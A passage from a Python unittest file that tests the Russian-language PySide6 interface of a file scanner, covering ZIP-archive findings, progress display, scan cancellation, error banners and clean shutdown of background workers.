        self.assertEqual(page.c_files.hint.text(), "Файлов на дисках: 0 · в ZIP-архивах: 2")
        self.assertEqual(page.c_archives.value.text(), "1")
        self.assertEqual(page.c_archives.hint.text(), "ZIP-архивы без распаковки · ошибок: 0")
        scope = page.scope_label.text()
        self.assertIn("записей в ZIP-архивах — 2, архивов — 1", scope)
        self.assertIn("пропущено по фильтру быстрого режима — 1", scope)  # readme.md
        self.assertEqual(page.banner.objectName(), "warningBanner")
        self.assertEqual(main.toasts[-1], ("Сканирование завершено: найдено 2 (0 угроз, 2 подозрений)", "warn"))

        # Selecting the archive finding shows container, entry and hash.
        row = by_loc[f"{zip_path} → bin/dropper.ps1"]
        page.table.selectRow(row)
        QApplication.processEvents()
        detail = page.detail_label.text()
        self.assertIn(f"Архив: {zip_path}", detail)
        self.assertIn("Запись: bin/dropper.ps1", detail)
        self.assertIn("SHA-256: ", detail)
        self.assertIn("Правила: ", detail)

    # --- cancel / error / shutdown ---------------------------------------
    def test_live_progress_then_stop_cancels_scan(self):
        main, page = self._make_page()
        fake_scan, gate = self._fake_slow_scan(block_at=3)
        self.addCleanup(gate.set)
        with mock.patch.object(scanner_page_module.scanner, "scan", side_effect=fake_scan):
            page.start_scan("full", roots=[str(self.scan_dir)])
            self.assertTrue(page._loading)
            self.assertTrue(page.banner.objectName() == "infoBanner")
            # Wait for queued progress signals to reach the UI while the worker is still blocked.
            self._wait_until(lambda: "проверено файлов: 3" in page.banner.text(),
                             message="Прогресс сканирования не дошёл до интерфейса")
            self.assertTrue(page._loading)
            self.assertIn("Выполняется полное сканирование…", page.banner.text())
            self.assertEqual(page.c_files.value.text(), "3")
            self.assertIn("file3.exe", page.status_label.text())
            self.assertFalse(page.quick_btn.isEnabled())
            self.assertFalse(page.full_btn.isEnabled())
            self.assertTrue(page.stop_btn.isEnabled())
            self.assertFalse(page.zip_chk.isEnabled())
            self.assertFalse(page.progress.isHidden())
            self.assertFalse(page.status_label.isHidden())

            page.stop_btn.click()
            self.assertTrue(page._stopping)
            self.assertTrue(page._cancel.is_set())
            self.assertFalse(page.stop_btn.isEnabled())
            self.assertEqual(page.stop_btn.text(), "Остановка…")
            self.assertEqual(page.banner.text(), "Остановка сканирования…")
            self.assertEqual(page.banner.objectName(), "warningBanner")

            self._wait_idle(page)
        self.assertTrue(page.last_result["cancelled"])
        self.assertEqual(page.last_result["files_scanned"], 3)
        self.assertEqual(page.banner.objectName(), "infoBanner")  # stopped without findings
        self.assertTrue(page.banner.text().startswith("Сканирование остановлено."))
        self.assertIn("Найдено угроз: 0, подозрений: 0", page.banner.text())
        self.assertIn("неполные", page.banner.text())
        self.assertFalse(page.scope_label.isHidden())
        self.assertIn("остановлено пользователем", page.scope_label.text())
        self.assertIn("результаты неполные", page.scope_label.text())
        self.assertEqual(page.c_files.value.text(), "3")
        self.assertEqual(main.toasts[-1], ("Сканирование остановлено: найдено 0", "info"))
        self.assertTrue(page.quick_btn.isEnabled())
        self.assertTrue(page.full_btn.isEnabled())
        self.assertFalse(page.stop_btn.isEnabled())
        self.assertEqual(page.stop_btn.text(), "Остановить")
        self.assertTrue(page.zip_chk.isEnabled())
        self.assertTrue(page.progress.isHidden())
        self.assertTrue(page.status_label.isHidden())
        self.assertIsNone(page._cancel)
        self.assertFalse(page._stopping)
        self.assertTrue(page.has_run)

    def test_worker_error_shows_banner_and_restores_controls(self):
        main, page = self._make_page()
        with mock.patch.object(scanner_page_module.scanner, "scan", side_effect=RuntimeError("диск недоступен")):
            page.start_scan("quick", roots=[str(self.scan_dir)])
            self._wait_idle(page)
        self.assertFalse(page.has_run)
        self.assertEqual(page.last_result, {})
        self.assertEqual(page.banner.objectName(), "warningBanner")
        self.assertEqual(page.banner.text(), "Ошибка сканирования: диск недоступен")
        self.assertEqual(page.c_files.value.text(), "—")
        self.assertEqual(page.c_files.hint.text(), "Сканирование не выполнено")
        self.assertTrue(page.scope_label.isHidden())
        self.assertTrue(page.quick_btn.isEnabled())
        self.assertTrue(page.full_btn.isEnabled())
        self.assertFalse(page.stop_btn.isEnabled())
        self.assertTrue(page.zip_chk.isEnabled())
        self.assertTrue(page.progress.isHidden())
        self.assertTrue(page.status_label.isHidden())
        self.assertEqual(main.toasts[-1], ("Ошибка сканирования: диск недоступен", "bad"))

    def test_shutdown_cancels_worker_and_waits(self):
        _main, page = self._make_page()
        fake_scan, gate = self._fake_slow_scan(block_at=None)
        self.addCleanup(gate.set)
        with mock.patch.object(scanner_page_module.scanner, "scan", side_effect=fake_scan):
            page.start_scan("quick", roots=[str(self.scan_dir)])
            self._wait_until(lambda: "проверено файлов: 1" in page.banner.text())
            workers = list(page._tx_workers)
            self.assertTrue(workers)
            cancel = page._cancel
            page.shutdown(timeout_ms=5000)
            self.assertTrue(cancel.is_set())
            self.assertTrue(all(not w.isRunning() for w in workers))
            self.assertTrue(page._stopping)
            QApplication.processEvents()
            self._wait_idle(page)
        self.assertTrue(page.last_result["cancelled"])
        self.assertTrue(page.banner.text().startswith("Сканирование остановлено."))

    def test_base_page_shutdown_waits_for_background_worker(self):
        from totalityx.ui.pages.base import BasePage
        from totalityx.ui.widgets import run_task

        page = BasePage(FakeMain({}))
        self.addCleanup(page.deleteLater)
        gate = threading.Event()
        started = threading.Event()
        self.addCleanup(gate.set)

        def work():
            started.set()
            gate.wait(5.0)
            return "ok"

        worker = run_task(page, work)
        self.assertTrue(started.wait(2.0))
        self.assertTrue(worker.isRunning())
        threading.Timer(0.25, gate.set).start()
        t0 = time.monotonic()
        page.shutdown(timeout_ms=5000)
        elapsed = time.monotonic() - t0
        self.assertGreaterEqual(elapsed, 0.15)
        self.assertFalse(worker.isRunning())
        # A zero timeout must not hang on a still-running worker.
        gate.clear()
        started.clear()
        worker2 = run_task(page, work)
        self.assertTrue(started.wait(2.0))
        t0 = time.monotonic()
        page.shutdown(timeout_ms=0)
        self.assertLess(time.monotonic() - t0, 1.0)
        self.assertTrue(worker2.isRunning())
        gate.set()
        self.assertTrue(worker2.wait(3000))

    def test_main_window_close_stops_running_scan(self):
        from PySide6.QtGui import QPalette

        from totalityx.ui.main_window import MainWindow

        app = QApplication.instance()
        old_style = app.styleSheet()
        old_palette = QPalette(app.palette())
        self.addCleanup(lambda: app.setStyleSheet(old_style))
        self.addCleanup(lambda: app.setPalette(old_palette))
        win = MainWindow(dict(config.DEFAULTS))
        try:
            win.navigate("scanner")
            page = win.pages["scanner"]
            self.assertIsInstance(page, ScannerPage)
            # Let the dashboard finish its background loaders before starting the test scan.
            self._wait_until(
                lambda: all(not any(w.isRunning() for w in list(getattr(p, "_tx_workers", [])))
                            for p in win.pages.values()),
                timeout=15.0, message="Фоновые задачи главного окна не завершились",
            )
            fake_scan, gate = self._fake_slow_scan(block_at=None)
            self.addCleanup(gate.set)
            with mock.patch.object(scanner_page_module.scanner, "scan", side_effect=fake_scan):
                page.start_scan("quick", roots=[str(self.scan_dir)])
                self._wait_until(lambda: page._loading and "проверено файлов: 1" in page.banner.text())
                workers = list(page._tx_workers)
                self.assertTrue(workers)
                cancel = page._cancel
                started = time.monotonic()
                win.close()
                elapsed = time.monotonic() - started
                self.assertLess(elapsed, 3.0)
                self.assertTrue(cancel.is_set())
                self.assertTrue(all(not w.isRunning() for w in workers))
                # Every page's background workers (e.g. dashboard loaders) are waited for too:
                # no QThread may still be running when Qt tears the window down.
                for pid, other in win.pages.items():
                    for w in list(getattr(other, "_tx_workers", [])):
                        self.assertFalse(w.isRunning(), f"воркер страницы {pid} всё ещё выполняется")
                QApplication.processEvents()
        finally:
            win.close()
            QApplication.processEvents()


if __name__ == "__main__":
    unittest.main()
